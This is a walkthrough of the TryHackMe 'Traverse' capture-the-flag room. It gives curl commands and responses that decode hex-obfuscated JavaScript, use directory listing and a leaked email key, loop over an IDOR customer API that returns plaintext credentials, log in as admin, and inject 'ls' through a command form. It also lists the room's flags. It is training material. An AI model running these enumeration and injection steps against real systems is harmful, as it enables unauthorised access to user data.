# [TryHackMe | Traverse](https://tryhackme.com/room/traverse) Challenge Room Solution Writeup

### What type of encoding is used by the hackers to obfuscate the JavaScript file?

Inspect the root page (`/`) to discover two `JavaScript` references, as well as `/img/` and `/logs/` directory paths.

```html
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP
<!-- Rest PHP code and html content -->


<!DOCTYPE html>
<html lang="en">


<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tourism Website</title>
 
    <script src='/tailwind.min.js'></script> <!-- THIS IS OFFICIAL FILE - DO NOT CHANGE IT -->
  <script src='custom.min.js'></script> <!-- THIS IS CUSTOM JS FILE-->
  <link rel="stylesheet" href="/style.css">
</head>


<body>
  <!-- Navigation Bar -->
  <nav class="bg-gray-900 text-white p-6">
    <div class="flex justify-between items-center">
      <a href="/" class="text-lg font-bold">Tourism MHT </a>
      <ul class="flex items-center gap-5">
	  <!--  <li><a href="/img" class="hover:text-gray-300">Logs</a></li>  Please keep all images in this folder -->
      <!--  <li><a href="./logs" class="hover:text-gray-300">Logs</a></li>  DevOps team to check and remove it later on -->


        
              
      </ul>
    </div>
  </nav>

  <!-- Main Content -->
  <main class=" mx-auto py-8  h-[80vh] flex items-center justify-center">

    <div class="rounded overflow-hidden shadow-lg bg-white  p-8 flex ">
		        <h2 class="text-gray-700 text-3xl py-6"> FINALLY HACKED !!! I HATE MINIFIED JAVASCRIPT</h2>
	    </div>

  </main>

  <!-- Footer -->
  <footer class="bg-gray-900 text-white flex items-center justify-center">
    <div class="text-center p-4">
      <p>&copy; 2023 Tourism.mht. All rights reserved.</p>
    </div>
  </footer></body>

</html>
```

Inspect `/custom.min.js` to discover **hex** encoding. 

```bash
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/custom.min.js
// I WILL KEEP THE OBFUSCATED SO NO ONE CAN UNDERSTAND

28 66 75 6E 63 74 69 6F 6E 28 29 7B 66 75 6E 63 74 69 6F 6E 20 64 6F 4E 6F 74 68 69 6E 67 28 29 7B 7D 76 61 72 20 6E 3D 22 44 49 52 45 43 54 4F 52 59 22 3B 76 61 72 20 65 3D 22 4C 49 53 54 49 4E 47 22 3B 76 61 72 20 6F 3D 22 49 53 20 54 48 45 22 3B 76 61 72 20 69 3D 22 4F 4E 4C 59 20 57 41 59 22 3B 76 61 72 20 66 3D 6E 75 6C 6C 3B 76 61 72 20 6C 3D 66 61 6C 73 65 3B 76 61 72 20 64 3B 69 66 28 66 3D 3D 3D 6E 75 6C 6C 29 7B 63 6F 6E 73 6F 6C 65 2E 6C 6F 67 28 22 46 6C 61 67 3A 22 2B 6E 2B 22 20 22 2B 65 2B 22 20 22 2B 6F 2B 22 20 22 2B 69 29 3B 64 3D 75 6E 64 65 66 69 6E 65 64 7D 65 6C 73 65 20 69 66 28 74 79 70 65 6F 66 20 66 3D 3D 3D 22 75 6E 64 65 66 69 6E 65 64 22 29 7B 64 3D 75 6E 64 65 66 69 6E 65 64 7D 65 6C 73 65 7B 69 66 28 6C 29 7B 64 3D 75 6E 64 65 66 69 6E 65 64 7D 65 6C 73 65 7B 28 66 75 6E 63 74 69 6F 6E 28 29 7B 69 66 28 64 29 7B 66 6F 72 28 76 61 72 20 6E 3D 30 3B 6E 3C 31 30 3B 6E 2B 2B 29 7B 63 6F 6E 73 6F 6C 65 2E 6C 6F 67 28 22 54 68 69 73 20 63 6F 64 65 20 64 6F 65 73 20 6E 6F 74 68 69 6E 67 2E 22 29 7D 64 6F 4E 6F 74 68 69 6E 67 28 29 7D 65 6C 73 65 7B 64 6F 4E 6F 74 68 69 6E 67 28 29 7D 7D 29 28 29 7D 7D 7D 29 28 29 3B
```

### What is the flag value after deobfuscating the file?

Pipe the output to `xxd` to decrypt the `hex`.

```bash
root@ip-ATTACKER_IP:~# curl -sX GET http://TARGET_IP/custom.min.js | tail -n +2 | xxd -r -p
(function(){function doNothing(){}var n="DIRECTORY";var e="LISTING";var o="IS THE";var i="ONLY WAY";var f=null;var l=false;var d;if(f===null){console.log("Flag:"+n+" "+e+" "+o+" "+i);d=undefined}else if(typeof f==="undefined"){d=undefined}else{if(l){d=undefined}else{(function(){if(d){for(var n=0;n<10;n++){console.log("This code does nothing.")}doNothing()}else{doNothing()}})()}}})();
```

Paste the `JavaScript` into [webcrack](https://webcrack.netlify.app/) to deobfuscate and make it more readable.

```js
(function () {
  function doNothing() {}
  var n = "DIRECTORY";
  var e = "LISTING";
  var o = "IS THE";
  var i = "ONLY WAY";
  var f = null;
  var l = false;
  var d;
  if (f === null) {
    console.log("Flag:" + n + " " + e + " " + o + " " + i);
    d = undefined;
  } else if (typeof f === "undefined") {
    d = undefined;
  } else if (l) {
    d = undefined;
  } else {
    (function () {
      if (d) {
        for (var n = 0; n < 10; n++) {
          console.log("This code does nothing.");
        }
        doNothing();
      } else {
        doNothing();
      }
    })();
  }
})();
```

The captured flag is **DIRECTORY LISTING IS THE ONLY WAY**.

### Logging is an important aspect. What is the name of the file containing email dumps?

Inspect `/logs/` to discover a reference to **email_dump.txt**.

```html
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/logs/
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<html>
 <head>
  <title>Index of /logs</title>
 </head>
 <body>
<h1>Index of /logs</h1>
  <table>
   <tr><th valign="top"><img src="/icons/blank.gif" alt="[ICO]"></th><th><a href="?C=N;O=D">Name</a></th><th><a href="?C=M;O=A">Last modified</a></th><th><a href="?C=S;O=A">Size</a></th><th><a href="?C=D;O=A">Description</a></th></tr>
   <tr><th colspan="5"><hr></th></tr>
<tr><td valign="top"><img src="/icons/back.gif" alt="[PARENTDIR]"></td><td><a href="/">Parent Directory</a></td><td>&nbsp;</td><td align="right">  - </td><td>&nbsp;</td></tr>
<tr><td valign="top"><img src="/icons/text.gif" alt="[TXT]"></td><td><a href="email_dump.txt">email_dump.txt</a></td><td align="right">2023-05-26 06:11  </td><td align="right">450 </td><td>&nbsp;</td></tr>
   <tr><th colspan="5"><hr></th></tr>
</table>
<address>Apache/2.4.41 (Ubuntu) Server at TARGET_IP Port 80</address>
</body></html>
```

### The logs folder contains email logs and has a message for the software team lead. What is the name of the directory that Bob has created?

Inspect `/logs/email_dump.txt` to discover a key file named `THM{100100111}`, which may be used to open an API folder named after the first phase of SSDLC (**planning**).

```http
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/logs/email_dump.txt
From: Bob <bob@tourism.mht>
To: Mark <mark@tourism.mht>
Subject: API Credentials

Hey Mark,

Sorry I had to rush earlier for the holidays, but I have created the directory for you with all the required information for the API.
You loved SSDLC so much, I named the API folder under the name of the first phase of SSDLC.
This page is password protected and can only be opened through the key. THM{100100111}

See ya after the holidays

Bob.
```

### What is the key file for opening the directory that Bob has created for Mark?

From the previous question, the key file is **THM{100100111}**.

### What is the email address for ID 5 using the leaked API endpoint?

Inspect `/planning/` to discover the `POST` parameter `password`.

```html
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/planning/
<!DOCTYPE html>
<html lang="en">


<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tourism Website</title>
 
    <script src='../tailwind.min.js'></script> <!-- THIS IS OFFICIAL FILE - DO NOT CHANGE IT -->
  <script src='custom.min.js'></script> <!-- THIS IS CUSTOM JS FILE-->
  <link rel="stylesheet" href="../style.css">
</head>


<body>
  <!-- Navigation Bar -->
  <nav class="bg-gray-900 text-white p-6">
    <div class="flex justify-between items-center">
      <a href="/" class="text-lg font-bold">Tourism MHT </a>
      <ul class="flex items-center gap-5">
	  <!--  <li><a href="/img" class="hover:text-gray-300">Logs</a></li>  Please keep all images in this folder -->
      <!--  <li><a href="./logs" class="hover:text-gray-300">Logs</a></li>  DevOps team to check and remove it later on -->


        
              
      </ul>
    </div>
  </nav>

  <!-- Main Content -->
<main class=" mx-auto py-8  min-h-[80vh] flex items-center justify-center gap-10 flex-col xl:flex-row">
 <div class="fixed inset-0  flex items-center justify-center bg-gray-900 bg-opacity-50"><div class="bg-white rounded p-8 max-w-sm mx-auto"><form method="POST"><label class="block mb-4">Please enter the password:</label><input type="password" name="password" class="w-full p-2 border rounded"><button type="submit" class="bg-gray-900 text-white px-4 py-2 mt-4 rounded hover:bg-gray-700">Submit</button></form></div></div> 
</main>
  <!-- Footer -->
  <footer class="bg-gray-900 text-white flex items-center justify-center">
    <div class="text-center p-4">
      <p>&copy; 2023 Tourism.mht. All rights reserved.</p>
    </div>
  </footer></body>
</html>
```

Send a `POST` request to `/planning/` with `password=THM{100100111}` to discover the API instructions which expose a potential IDOR vulnerability via the parameter `customer_id`.

```html
root@ip-ATTACKER_IP:~# curl -X POST http://TARGET_IP/planning/ -d 'password=THM{100100111}'
<!DOCTYPE html>
<html lang="en">


<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tourism Website</title>
 
    <script src='../tailwind.min.js'></script> <!-- THIS IS OFFICIAL FILE - DO NOT CHANGE IT -->
  <script src='custom.min.js'></script> <!-- THIS IS CUSTOM JS FILE-->
  <link rel="stylesheet" href="../style.css">
</head>


<body>
  <!-- Navigation Bar -->
  <nav class="bg-gray-900 text-white p-6">
    <div class="flex justify-between items-center">
      <a href="/" class="text-lg font-bold">Tourism MHT </a>
      <ul class="flex items-center gap-5">
	  <!--  <li><a href="/img" class="hover:text-gray-300">Logs</a></li>  Please keep all images in this folder -->
      <!--  <li><a href="./logs" class="hover:text-gray-300">Logs</a></li>  DevOps team to check and remove it later on -->


        
              
      </ul>
    </div>
  </nav>

  <!-- Main Content -->
<main class=" mx-auto py-8  min-h-[80vh] flex items-center justify-center gap-10 flex-col xl:flex-row">
 <div class="rounded overflow-hidden shadow-lg bg-white p-8 "><p class="mb-4"><strong>Instructions:</strong></p><ul class="list-disc pl-8 mb-4"><li class="mb-2"><strong>Base URL:</strong> MACHINE IP Address</li><li class="mb-2"><strong>Endpoint:</strong> api/?customer_id=1</li><li class="mb-2"><strong>HTTP Method:</strong> GET</li><li class="mb-2"><strong>Parameters:</strong></li></ul><ul class="list-disc pl-8 mb-4"><li>{id}: The customer ID for retrieving customer information</li></ul><p class="mb-8"><strong>API Request:</strong></p><pre class="mb-4 bg-gray-100 p-4 rounded-lg">GET http://MACHINE IP/api/?customer_id=1</pre></div><div class="rounded overflow-hidden shadow-lg bg-white p-8 "><p class="mb-4"><strong>API Response:</strong></p><pre class="mb-4 bg-gray-100 p-4 rounded-lg">{
            "data": {
                "id": "1",
                "name": "string",
                "email": "example@example.com",
                "password": "*****",
                "timestamp": "0000-00-00 00:00:00",
                "role": "user/admin",
                "loginURL": "https://example.com/loginURL",
                "isadmin": "boolean"
            },
            "response_code": 200,
            "response_desc": "Success"
        }</pre></div> 
</main>
  <!-- Footer -->
  <footer class="bg-gray-900 text-white flex items-center justify-center">
    <div class="text-center p-4">
      <p>&copy; 2023 Tourism.mht. All rights reserved.</p>
    </div>
  </footer></body>
</html>
```

Make a request to `/api/` with `customer_id=5` to discover `email=`**john[@]traverse[.]com**.

```json
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/api/?customer_id=5
{"data":{"id":"5","name":"John","email":"john@traverse.com","password":"qwerty5","timestamp":"2023-05-23 04:47:25","role":"user","loginURL":"\/client","isadmin":"0"},"response_code":200,"response_desc":"Success"}
```

### What is the ID for the user with admin privileges?

Having discovered a potential IDOR vulnerability in `/api/?customer_id=x`, try iterating this variable.

```json
root@ip-ATTACKER_IP:~# for x in $(seq -1 8); do curl -X GET "http://TARGET_IP/api/?customer_id=$x"; echo; done
{"data":null,"response_code":404,"response_desc":"Customer not found"}
{"data":null,"response_code":404,"response_desc":"Customer not found"}
{"data":{"id":"1","name":"Alice","email":"alice@traverse.com","password":"qwerty1","timestamp":"2023-05-23 04:47:25","role":"user","loginURL":"\/client","isadmin":"0"},"response_code":200,"response_desc":"Success"}
{"data":{"id":"2","name":"Bob","email":"bob@traverse.com","password":"qwerty2","timestamp":"2023-05-23 04:47:25","role":"user","loginURL":"\/client","isadmin":"0"},"response_code":200,"response_desc":"Success"}
{"data":{"id":"3","name":"admin","email":"realadmin@traverse.com","password":"admin_key!!!","timestamp":"2023-05-23 04:47:25","role":"admin","loginURL":"\/realadmin","isadmin":"1"},"response_code":200,"response_desc":"Success"}
{"data":{"id":"4","name":"Mark","email":"mark@traverse.com","password":"qwerty4","timestamp":"2023-05-23 04:47:25","role":"user","loginURL":"\/client","isadmin":"0"},"response_code":200,"response_desc":"Success"}
{"data":{"id":"5","name":"John","email":"john@traverse.com","password":"qwerty5","timestamp":"2023-05-23 04:47:25","role":"user","loginURL":"\/client","isadmin":"0"},"response_code":200,"response_desc":"Success"}
{"data":{"id":"6","name":"Julliet","email":"julliet@traverse.com","password":"qwerty6","timestamp":"2023-05-23 04:47:26","role":"user","loginURL":"\/client","isadmin":"0"},"response_code":200,"response_desc":"Success"}
{"data":{"id":"7","name":"Janet","email":"janet@traverse.com","password":"qwerty7","timestamp":"2023-05-23 04:47:26","role":"user","loginURL":"\/client","isadmin":"0"},"response_code":200,"response_desc":"Success"}
{"data":null,"response_code":404,"response_desc":"Customer not found"}
```

User **3** has admin privileges.

### What is the endpoint for logging in as the admin? Mention the last endpoint instead of the URL. For example, if the answer is URL is tryhackme[.]com/admin - Just write /admin.

From the previous question, the login enpoint for the admin is **/realadmin**.

### The attacker uploaded a web shell and renamed a file used for managing the server. Can you find the name of the web shell that the attacker has uploaded?

Inspect `/realadmin` to discover the admin login `POST` parameters `email-user` and `password-user`.

```html
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/realadmin/


<!DOCTYPE html>
<html lang="en">


<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tourism Website</title>
 
    <script src='../tailwind.min.js'></script> <!-- THIS IS OFFICIAL FILE - DO NOT CHANGE IT -->
  <script src='custom.min.js'></script> <!-- THIS IS CUSTOM JS FILE-->
  <link rel="stylesheet" href="../style.css">
</head>


<body>
  <!-- Navigation Bar -->
  <nav class="bg-gray-900 text-white p-6">
    <div class="flex justify-between items-center">
      <a href="/" class="text-lg font-bold">Tourism MHT </a>
      <ul class="flex items-center gap-5">
	  <!--  <li><a href="/img" class="hover:text-gray-300">Logs</a></li>  Please keep all images in this folder -->
      <!--  <li><a href="./logs" class="hover:text-gray-300">Logs</a></li>  DevOps team to check and remove it later on -->


        
              
      </ul>
    </div>
  </nav>

    <!-- Main Content -->
    <main class=" mx-auto py-8  h-[80vh] flex items-center justify-center">


        <div
            class="w-full bg-white rounded-lg shadow dark:border md:mt-0 sm:max-w-md xl:p-0 dark:bg-gray-800 dark:border-gray-700">
            <div class="p-6 space-y-4 md:space-y-6 sm:p-8">
                <h1 class="text-xl font-bold leading-tight tracking-tight text-gray-900 md:text-2xl dark:text-white">
                    Admin Login
                </h1>
                <form class="space-y-4 md:space-y-6" action="#" method="POST">
                    <div>
                        <label for="email-user"
                            class="block mb-2 text-sm font-medium text-gray-900 dark:text-white">                           Email</label>
                        <input type="email" name="email-user" id="email-user"
                            class="bg-gray-50 border border-gray-300 text-gray-900 sm:text-sm rounded-lg focus:ring-primary-600 focus:border-primary-600 block w-full p-2.5 dark:bg-gray-700 dark:border-gray-600 dark:placeholder-gray-400 dark:text-white dark:focus:ring-blue-500 dark:focus:border-blue-500"
                            placeholder="name@emaple.com" required="">
                    </div>
                    <div>
                        <label for="password"
                            class="block mb-2 text-sm font-medium text-gray-900 dark:text-white">Password</label>
                        <input type="password" name="password-user" id="password-user" placeholder="••••••••"
                            class="bg-gray-50 border border-gray-300 text-gray-900 sm:text-sm rounded-lg focus:ring-primary-600 focus:border-primary-600 block w-full p-2.5 dark:bg-gray-700 dark:border-gray-600 dark:placeholder-gray-400 dark:text-white dark:focus:ring-blue-500 dark:focus:border-blue-500"
                            required="">
                    </div>

                    <button type="submit" class="w-full text-white bg-black p-2 rounded-lg">Login</button>
                </form>
					            </div>
        </div>

    </main>
	


  <!-- Footer -->
  <footer class="bg-gray-900 text-white flex items-center justify-center">
    <div class="text-center p-4">
      <p>&copy; 2023 Tourism.mht. All rights reserved.</p>
    </div>
  </footer></body>

</html>
```

Log in with the admin credentials to discover a redirect to `/realadmin/main.php`.

```html
root@ip-ATTACKER_IP:~# curl -c cookies.txt -iX POST http://TARGET_IP/realadmin/ -d 'email-user=realadmin@traverse.com&password-user=admin_key!!!'
HTTP/1.1 302 Found
Date: Thu, 26 Nov 2026 20:48:24 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=qaqu1197p2o4be51ld7e8rsign; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Location: main.php
Content-Length: 0
Content-Type: text/html; charset=UTF-8
```

Inspect `/realadmin/main.php` to discover a `POST` form with parameter `commands` which exposes a potential command injection vulnerability.

```html
root@ip-ATTACKER_IP:~# curl -b cookies.txt -sX GET http://TARGET_IP/realadmin/main.php | sed '/<style\b/,/<\/style>/d'


<!DOCTYPE html>
<html lang="en">


<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tourism Website</title>
 
    <script src='../tailwind.min.js'></script> <!-- THIS IS OFFICIAL FILE - DO NOT CHANGE IT -->
  <script src='custom.min.js'></script> <!-- THIS IS CUSTOM JS FILE-->
  <link rel="stylesheet" href="../style.css">
</head>


<body>
  <!-- Navigation Bar -->
  <nav class="bg-gray-900 text-white p-6">
    <div class="flex justify-between items-center">
      <a href="/" class="text-lg font-bold">Tourism MHT </a>
      <ul class="flex items-center gap-5">
	  <!--  <li><a href="/img" class="hover:text-gray-300">Logs</a></li>  Please keep all images in this folder -->
      <!--  <li><a href="./logs" class="hover:text-gray-300">Logs</a></li>  DevOps team to check and remove it later on -->


                        <li>
                    <a href="#" class="hover:text-gray-300">
                        admin (admin)                    </a>
                </li>
                <li>
                    <a href="../api/logout.php" class="text-red-300 hover:text-red">Logout</a>
                </li>
              
      </ul>
    </div>
  </nav>

<body>
  <div class="container w-full">

      <h2 class="heading">Welcome to Admin Page</h2>
OS Version: #84~20.04.1-Ubuntu SMP Mon Jan 20 22:14:54 UTC 2025<br>Current Time: 2026-11-26 20:56:15<br>Logged-in User: ubuntu<br><br>You can also execute commands using following drop down <br><br>    <form method="POST" name="main.php">
        
    <div class="input-field1">
	
        <!--<input type="text" name="cmd" autofocus id="cmd" size="80">-->
			<select name="commands">
  <option value="whoami">System Owner</option>
  <option value="pwd">Current Directory</option>
</select>
        <input type="submit" value="Execute" class="bg-black-200">
      </div>
    </form>
    <pre>
    </pre>
  </div>
    <!-- Footer -->
  <footer class="bg-gray-900 text-white flex items-center justify-center">
    <div class="text-center p-4">
      <p>&copy; 2023 Tourism.mht. All rights reserved.</p>
    </div>
  </footer></body>
</html>
```

Try listing the current directory contents to discover a password for accessing the original file manager (`THM{10101}`), in addition to multiple files, including **thm_shell.php**.

```html
root@ip-10-64-90-86:~# curl -b cookies.txt -sX POST http://TARGET_IP/realadmin/main.php -d 'commands=ls' | sed '/<style\b/,/<\/style>/d'


<!DOCTYPE html>
<html lang="en">


<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tourism Website</title>
 
    <script src='../tailwind.min.js'></script> <!-- THIS IS OFFICIAL FILE - DO NOT CHANGE IT -->
  <script src='custom.min.js'></script> <!-- THIS IS CUSTOM JS FILE-->
  <link rel="stylesheet" href="../style.css">
</head>


<body>
  <!-- Navigation Bar -->
  <nav class="bg-gray-900 text-white p-6">
    <div class="flex justify-between items-center">
      <a href="/" class="text-lg font-bold">Tourism MHT </a>
      <ul class="flex items-center gap-5">
	  <!--  <li><a href="/img" class="hover:text-gray-300">Logs</a></li>  Please keep all images in this folder -->
      <!--  <li><a href="./logs" class="hover:text-gray-300">Logs</a></li>  DevOps team to check and remove it later on -->


                        <li>
                    <a href="#" class="hover:text-gray-300">
                        admin (admin)                    </a>
                </li>
                <li>
                    <a href="../api/logout.php" class="text-red-300 hover:text-red">Logout</a>
                </li>
              
      </ul>
    </div>
  </nav>

<body>
  <div class="container w-full">

      <h2 class="heading">Welcome to Admin Page</h2>
OS Version: #84~20.04.1-Ubuntu SMP Mon Jan 20 22:14:54 UTC 2025<br>Current Time: 2026-11-26 21:11:40<br>Logged-in User: ubuntu<br><br>You can also execute commands using following drop down <br><br>    <form method="POST" name="main.php">
        
    <div class="input-field1">
	
        <!--<input type="text" name="cmd" autofocus id="cmd" size="80">-->
			<select name="commands">
  <option value="whoami">System Owner</option>
  <option value="pwd">Current Directory</option>
</select>
        <input type="submit" value="Execute" class="bg-black-200">
      </div>
    </form>
    <pre>
<br> Password for accessing original file manager: THM{10101}<br>index.php
main.php
renamed_file_manager.php
thm_shell.php
    </pre>
  </div>
    <!-- Footer -->
  <footer class="bg-gray-900 text-white flex items-center justify-center">
    <div class="text-center p-4">
      <p>&copy; 2023 Tourism.mht. All rights reserved.</p>
    </div>
  </footer></body>
</html>
```

Inspect the contents of `/realadmin/thm_shell.php` to discover a dummy file.

```html
root@ip-10-64-90-86:~# curl -b cookies.txt -X GET http://TARGET_IP/realadmin/thm_shell.php
YOU HAVE FOUND THE BAD SHELL UPLOADED BY ATTACKER
```

### What is the name of the file renamed by the attacker for managing the web server?

From the previous question, the renamed file is **renamed_file_manager.php**.

### Can you use the file manager to restore the original website by removing the "FINALLY HACKED" message? What is the flag value after restoring the main website?

Inspect `/realadmin/renamed_file_manager.php` to discover a `POST` form with parameters `fm_usr`, `fm_pwd`, and `token` (which is hidden). 

```html
root@ip-10-64-90-86:~# curl -b cookies.txt -sX GET http://TARGET_IP/realadmin/renamed_file_manager.php | sed '/<style\b/,/<\/style>/d'
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
    <meta name="description" content="Web based File Manager in PHP, Manage your files efficiently and easily with My File Manager">
    <meta name="author" content="CCP Programmers">
    <meta name="robots" content="noindex, nofollow">
    <meta name="googlebot" content="noindex">
        <title>ADMIN FILE MANAGER</title>
    <link rel="preconnect" href="https://cdn.jsdelivr.net" crossorigin/><link rel="dns-prefetch" href="https://cdn.jsdelivr.net"/>    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.2.2/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-Zenh87qX5JnK2Jl0vWa8Ck2rdkQ2Bzep5IDxbcnCeuOxjzrPF/et3URy9Bv1WTRi" crossorigin="anonymous">
</head>
<body class="fm-login-page ">
<div id="wrapper" class="container-fluid">

            <section class="h-100">
            <div class="container h-100">
                <div class="row justify-content-md-center h-100">
                    <div class="card-wrapper">
                        <div class="card fat ">
                            <div class="card-body">
                                <form class="form-signin" action="" method="post" autocomplete="off">
                                    <div class="mb-3">

                                        <div class="text-center">
                                            <h1 class="card-title">ADMIN FILE MANAGER</h1>
                                        </div>
                                    </div>
                                    <hr />
                                    <div class="mb-3">
                                        <label for="fm_usr" class="pb-2">username</label>
                                        <input type="text" class="form-control" value ="admin" id="fm_usr" name="fm_usr" required autofocus>
                                    </div>

                                    <div class="mb-3">
                                        <label for="fm_pwd" class="pb-2">Password</label>
                                        <input type="password" class="form-control" id="fm_pwd" name="fm_pwd" required>
                                    </div>

                                    <div class="mb-3">
                                                                            </div>
                                    <input type="hidden" name="token" value="21241cb4e33cdfacd100ed23e90b356db5b51257cb7241bfdd73f5e09b391a9b" />
                                    <div class="mb-3">
                                        <button type="submit" class="btn btn-success btn-block w-100 mt-4" role="button">
                                            Sign in                                        </button>
                                    </div>
                                </form>
                            </div>
                        </div>
                        <div class="footer text-center">
                            &mdash;&mdash; &copy;
                             &mdash;&mdash;
                        </div>
                    </div>
                </div>
            </div>
        </section>

        </div>
<script src="https://code.jquery.com/jquery-3.6.1.min.js" integrity="sha256-o88AwQnZB+VDvE9tvIXrMQaPlFFSUTR+nldQm1LuPXQ=" crossorigin="anonymous"></script><script src="https://cdn.jsdelivr.net/npm/bootstrap@5.2.2/dist/js/bootstrap.bundle.min.js" integrity="sha384-OERcA2EqjJCMA+/3y+gxIOqMEjwtxJY7qPCqsdltbNJuaOe923+mo//f6V8Qbsw3" crossorigin="anonymous"></script></body>
</html>
```

Perform these next steps in browser. Log in with `admin` and `THM{10101}` to discover a redirect to `/realadmin/renamed_file_manager.php?p=`. Explore the interface to locate `index.php`. Click on it, then click the `edit` button. Change `$message` to anything else, save, then revisit the page. 

```html
root@ip-ATTACKER_IP:~# curl -X GET http://TARGET_IP/index.php                    
<!-- Rest PHP code and html content -->


<!DOCTYPE html>
<html lang="en">


<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Tourism Website</title>
 
    <script src='/tailwind.min.js'></script> <!-- THIS IS OFFICIAL FILE - DO NOT CHANGE IT -->
  <script src='custom.min.js'></script> <!-- THIS IS CUSTOM JS FILE-->
  <link rel="stylesheet" href="/style.css">
</head>


<body>
  <!-- Navigation Bar -->
  <nav class="bg-gray-900 text-white p-6">
    <div class="flex justify-between items-center">
      <a href="/" class="text-lg font-bold">Tourism MHT </a>
      <ul class="flex items-center gap-5">
	  <!--  <li><a href="/img" class="hover:text-gray-300">Logs</a></li>  Please keep all images in this folder -->
      <!--  <li><a href="./logs" class="hover:text-gray-300">Logs</a></li>  DevOps team to check and remove it later on -->


        
              
      </ul>
    </div>
  </nav>

  <!-- Main Content -->
  <main class=" mx-auto py-8  h-[80vh] flex items-center justify-center">

    <div class="rounded overflow-hidden shadow-lg bg-white  p-8 flex ">
		  <h1 class="text-gray-700 text-3xl py-6"> SUCCESSFULLY RESTORED WEBSITE FLAG: THM{WEBSITE_RESTORED}</h1>    </div>

  </main>

  <!-- Footer -->
  <footer class="bg-gray-900 text-white flex items-center justify-center">
    <div class="text-center p-4">
      <p>&copy; 2023 Tourism.mht. All rights reserved.</p>
    </div>
  </footer></body>

</html>
```

The captured flag is **THM{WEBSITE_RESTORED}**.